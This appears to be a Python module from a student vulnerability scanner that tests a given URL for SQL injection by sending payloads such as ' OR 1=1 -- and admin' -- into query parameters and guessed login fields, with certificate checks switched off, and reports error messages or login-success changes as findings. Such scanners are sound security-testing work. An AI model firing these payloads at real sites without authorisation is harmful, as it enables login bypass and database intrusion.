import sys
import json
import requests
import urllib3
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

SQL_ERRORS = [
    "sql syntax",
    "sqlite3",
    "sqlite error",
    "jdbc",
    "hsqldb",
    "org.h2",
    "psql",
    "postgresql",
    "mysql",
    "mysqli",
    "mysql_fetch",
    "pdoexception",
    "ora-",
    "unclosed quotation",
    "unclosed quotation mark",
    "quoted string not properly terminated",
    "syntax error",
    "warning: mysql",
    "pg_query",
    "odbc",
]

SUCCESS_KEYWORDS = [
    "login successful",
    "welcome",
    "database records",
    "dashboard",
    "logged in",
    "congratulations",
]


def find_sql_error(text: str) -> str | None:
    low = (text or "").lower()
    for err in SQL_ERRORS:
        if err in low:
            return err
    return None


def build_url_with_param(target_url: str, param: str, value: str) -> str:
    parsed = urlparse(target_url)
    params = parse_qs(parsed.query, keep_blank_values=True)
    updated = {k: list(v) for k, v in params.items()}
    updated[param] = [value]
    return urlunparse(
        (parsed.scheme, parsed.netloc, parsed.path, parsed.params, urlencode(updated, doseq=True), parsed.fragment)
    )


def run_builtin_sqlmap(target_url: str) -> list[dict]:
    vulnerabilities = []
    session = requests.Session()
    session.headers.update({"User-Agent": "FYP-Scanner-SQLi/1.0"})

    payloads = [
        "' OR 1=1 -- ",
        "' OR '1'='1",
        "admin' --",
        "'",
    ]
    user_fields = ["username", "user", "login", "email", "txtUser", "name"]
    pass_fields = ["password", "pass", "pwd", "txtPassword"]

    parsed = urlparse(target_url)

    # 1. Baseline GET & query parameter probing
    try:
        base_get = session.get(target_url, timeout=6, verify=False)
        base_get_text = base_get.text or ""
        base_get_len = len(base_get_text)
        base_get_status = base_get.status_code
    except Exception:
        base_get_text = ""
        base_get_len = 0
        base_get_status = 0

    query_params = parse_qs(parsed.query, keep_blank_values=True)
    if query_params:
        for param in query_params:
            for payload in payloads:
                test_url = build_url_with_param(target_url, param, payload)
                try:
                    res = session.get(test_url, timeout=6, verify=False)
                    body = res.text or ""
                    err = find_sql_error(body)
                    len_delta = abs(len(body) - base_get_len)
                    if err or (res.status_code >= 500 and len_delta > 0):
                        vulnerabilities.append({
                            "type": "SQL Injection",
                            "parameter": f"{param} (GET)",
                            "payload": payload,
                            "url": test_url,
                            "severity": "High",
                            "evidence": err or f"HTTP {res.status_code} response change ({len_delta} bytes delta)",
                            "request_raw": f"GET {test_url} HTTP/1.1\nHost: {parsed.netloc}",
                        })
                        return vulnerabilities
                except Exception:
                    continue

    # 2. POST login/form probing against a normal invalid-credential baseline
    for uf in user_fields:
        for pf in pass_fields:
            try:
                base_post = session.post(
                    target_url,
                    data={uf: "nonexistent_probe_user", pf: "wrong_password"},
                    timeout=6,
                    verify=False,
                )
                base_post_text = base_post.text or ""
                base_post_lower = base_post_text.lower()
                base_post_len = len(base_post_text)
            except Exception:
                continue

            for payload in payloads:
                try:
                    response = session.post(
                        target_url,
                        data={uf: payload, pf: "wrong_password"},
                        timeout=6,
                        verify=False,
                    )
                    body = response.text or ""
                    body_lower = body.lower()
                    err = find_sql_error(body)
                    new_success = any(
                        kw in body_lower and kw not in base_post_lower
                        for kw in SUCCESS_KEYWORDS
                    )
                    len_delta = abs(len(body) - base_post_len)

                    if err or new_success or (response.status_code >= 500 and len_delta > 0):
                        reason = (
                            f"SQL error ({err})"
                            if err
                            else ("auth/response keyword change vs baseline" if new_success else f"HTTP {response.status_code} ({len_delta}B delta)")
                        )
                        vulnerabilities.append({
                            "type": "SQL Injection",
                            "parameter": f"{uf} (POST)",
                            "payload": payload,
                            "url": target_url,
                            "severity": "High",
                            "evidence": f"Observed {reason} via '{uf}' with payload '{payload}'.",
                            "request_raw": (
                                f"POST {target_url} HTTP/1.1\n"
                                f"Host: {parsed.netloc}\n"
                                f"Content-Type: application/x-www-form-urlencoded\n\n"
                                f"{uf}={payload}&{pf}=wrong_password"
                            ),
                        })
                        return vulnerabilities
                except Exception:
                    continue

    return vulnerabilities


if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("[]")
        sys.exit(0)
    try:
        print(json.dumps(run_builtin_sqlmap(sys.argv[1])))
    except Exception:
        print("[]")
